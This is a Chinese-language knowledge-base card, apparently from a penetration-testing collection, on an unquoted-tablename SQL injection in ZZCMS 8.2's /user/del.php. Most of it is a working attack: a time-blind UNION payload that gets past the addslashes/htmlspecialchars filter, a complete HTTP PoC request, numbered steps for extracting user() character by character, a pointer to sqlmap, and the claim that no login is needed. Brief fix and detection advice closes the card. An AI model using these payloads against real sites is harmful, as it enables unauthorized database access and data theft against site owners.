---
id: web-generic-sqli-zzcms-del-php-tablename-unquoted-union-timeblind
title: ZZCMS 8.2 user/del.php 的 POST tablename 直拼 FROM 子句：表名位置无引号，addslashes/htmlspecialchars 无效，空表 payload 失效时用 where id=999999999 union select 1,2 and if(...,sleep(3),1)# 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: zzcms-del-tablename-unquoted-union-timeblind
tags:
- sqli
- zzcms
- php
- mysql
- tablename
- union
- time-blind
- extract
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: ZZCMS 8.2（原文标题与审计版本）
verification:
  verified_by: verifier-V1478
  verified_at: '2026-12-21T16:03:31+08:00'
  notes: 已对照正文与图04核对：/user/del.php 约130行 tablename 直拼 FROM（id 无逗号走 id 单引号分支，有逗号走 in 分支）；stopsqlin zc_check 为 addslashes(htmlspecialchars(trim)) 并 extract($_POST/$_GET)；原文公开 payload 空表失效的说明与改进 payload（where id=999999999 union select 1,2 and if((ascii(substr(user(),1,1))=114),sleep(3),1)#）与图04请求逐字一致（Content-Length 117、响应 743 字节、4047ms、含 login.php 跳转脚本与非法操作 alert、Cookie 仅 bdshare_firstime+PHPSESSID），卡内据此注明无需有效登录。affected_versions 按原文标题 zzcms8.2 设置。dedup：markit/check getip/adv2 等为不同入口 sink；dup-scan 无 pair。未本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-zzcms-del-php-tablename-unquoted-union-timeblind/
draft: false
kb_aliases:
- ZZCMS tablename 注入
- ZZCMS 8.2 表名注入
- zzcms_answer 注入
- user/del.php tablename
- 表名位置注入 ZZCMS
- where id=999999999 union select
---

## 一句话结论

ZZCMS 8.2 `/user/del.php` 经 `@extract($_POST)` 拿到 `$tablename`、`$id` 后直接拼 SQL：`select id,editor from ".$tablename." where id in (".$id.")`；表名位置没有引号包裹，`stopsqlin.php` 的 addslashes/htmlspecialchars/trim 全局过滤挡不住（也不能用单/双引号、`<`、`>`），向该文件 POST `tablename=zzcms_answer where id=999999999 union select 1,2 and if((ascii(substr(user(),1,1))=114),sleep(3),1)#` 即可用 UNION 行保证条件求值做时间盲注（原文响应 4,047 ms 证实 sleep(3) 执行；原文请求未带登录 Cookie，check.php 的登录跳转脚本不阻断后续执行）。

## 原理

- **全局过滤**：`/inc/conn.php` 包含 `/inc/stopsqlin.php`；`zc_check()` 对 POST/GET/COOKIE 依次 `trim` → `htmlspecialchars` → `addslashes`（未开 magic_quotes 时），随后 `@extract($_POST); @extract($_GET);` 把参数展开为同名变量。htmlspecialchars 会先把引号与 `<`/`>` 转成实体，因此注入串里不能出现引号和比较符号。
- **sink**：`/user/del.php` 约 130 行：
  - `if (strpos($id,",")>0) $sql="select id,editor from ".$tablename." where id in (". $id .")";`
  - `else $sql="select id,editor from ".$tablename." where id ='$id'";`
  `$tablename` 处在表名（标识符）位置、无引号包裹，引号过滤对它不起作用；把整个 WHERE/UNION 结构塞进 tablename 即可改写语句。
- **为什么用 UNION 变体**：`tablename=zzcms_answer where id = 1 and if((ascii(substr(user(),1,1)) =121),sleep(5),1)#` 这类公开 payload 依赖 `zzcms_answer` 表里有 id=1 的行才会对 `if()` 求值，表为空即失效。改为 `where id=999999999 union select 1,2 and if((ascii(substr(user(),1,1)) = 114),sleep(3),1)#`：第一段 SELECT 无结果，UNION 的常量行 `select 1, 2 and if(...)` 必定被求值——条件真则 sleep(3)，假则立即返回，`#` 注释掉原语句剩余部分。
- 注入串全程只用字母数字、空格、`=`、`,`、括号与 `#`，不需要引号或 `<>`，因此在 trim/htmlspecialchars/addslashes 之后仍原样进入 SQL。

## 触发条件

- 目标为 ZZCMS 8.2（同类结构版本），`/user/del.php` 可达。
- 注入点在 `tablename`（POST 生效，extract 展开）；`id` 无逗号走 `id ='$id'` 分支，tablename 仍可控。
- **无需有效登录**：原文 Burp 复现请求只带 PHPSESSID（无 UserName/PassWord），响应里既出现 check.php 的 `<script>location.href='/user/login.php';</script>` 又出现 del.php 后续的 `alert('非法操作！…')` 且耗时 4,047 ms——说明 check.php 的登录跳转脚本未终止后续逻辑，tablename 查询照常执行。注册登录普通用户（原文 test/test）是为了让 check.php 的登录校验通过，从而利用 check.php 内的 getip() 等语句（见关联卡）。

## 利用步骤

1. 抓取对 `/user/del.php` 的 POST 请求（原文请求仅带 PHPSESSID；响应顶部的 `/user/login.php` 跳转脚本不阻断 del.php 后续执行）。若要连带使用 check.php 内 getip() 等语句，再注册并登录普通用户（原文 test/test，Cookie 会增加 UserName、PassWord=md5(pass)）。
2. 向 `/user/del.php` POST：`id=1&tablename=zzcms_answer where id=999999999 union select 1,2 and if((ascii(substr(user(),1,1)) = 114),sleep(3),1)#`。
3. 对比响应时间：条件为真出现约 3 秒延迟（原文 Burp 显示 4,047 millis），为假立即返回——时间盲注 oracle。
4. 调整 `substr(user(),i,1)` 的位置与 ASCII 比较值逐位读取 `user()`、`database()` 等信息；或把 if 条件换成其他布尔/时间表达式。
5. 也可丢给 sqlmap（`-r` 请求文件）自动跑；同文件的 `tablename` 还可换成带 `id in (...)` 的分支。

## PoC

```http
POST /user/del.php HTTP/1.1
Host: target
Cookie: bdshare_firstime=1518262531074; PHPSESSID=jpeu0l4983924s20f6bk0ktkl0
Content-Type: application/x-www-form-urlencoded

id=1&tablename=zzcms_answer where id=999999999 union select 1,2 and if((ascii(substr(user(),1,1)) = 114),sleep(3),1)#
```

（原文截图请求未带 UserName/PassWord 登录 Cookie，响应 743 字节、耗时 4,047 ms。）

原公开 payload（表非空时可用，空表失效）：

```text
tablename=zzcms_answer where id = 1 and if((ascii(substr(user(),1,1)) =121),sleep(5),1)#
```

## 变体与关联

- 关联：[[web-generic-sqli-zzcms-check-getip-client-ip-form-readback]]、[[web-generic-sqli-zzcms-logincheck-getip-xff-update-injection]]（同 CMS 的 getip()/X-Forwarded-For 注入，不同 sink）。
- 关联：[[web-generic-sqli-zzcms-markit-request-uri-insert-time-blind]]（同出于 `/user/del.php` 的 markit REQUEST_URI 注入，不同条目）。
- 关联：[[web-php-zzcms-del-php-img-db-field-secondary-unlink]]（同文件 tablename 分支的删除路径二次注入链）。
- 变体：tablename 换成其它表/子查询、或利用 `id in (...)` 分支（id 带逗号）进一步拼接。
- 边界：开启 `magic_quotes_gpc` 时引号被转义但本 payload 不依赖引号；有严格表名白名单或参数化时失效；`htmlspecialchars` 使 `<`/`>` 不可用，需改用等价表达式。

## 检测与防御

- 修复：表名用白名单/枚举映射，禁止从请求参数取值拼 SQL；`id in (...)` 先按逗号拆分再做整型校验或参数化。
- 修复：去掉 `extract($_POST)`/`extract($_GET)`，避免请求参数直接成为 `$tablename` 等内部变量。
- 检测：参数中出现 `tablename=` 且值含 `where`/`union`/`#` 等 SQL 片段；`del.php` 响应时间异常（秒级 sleep）；同一用户高频删除/查询请求。
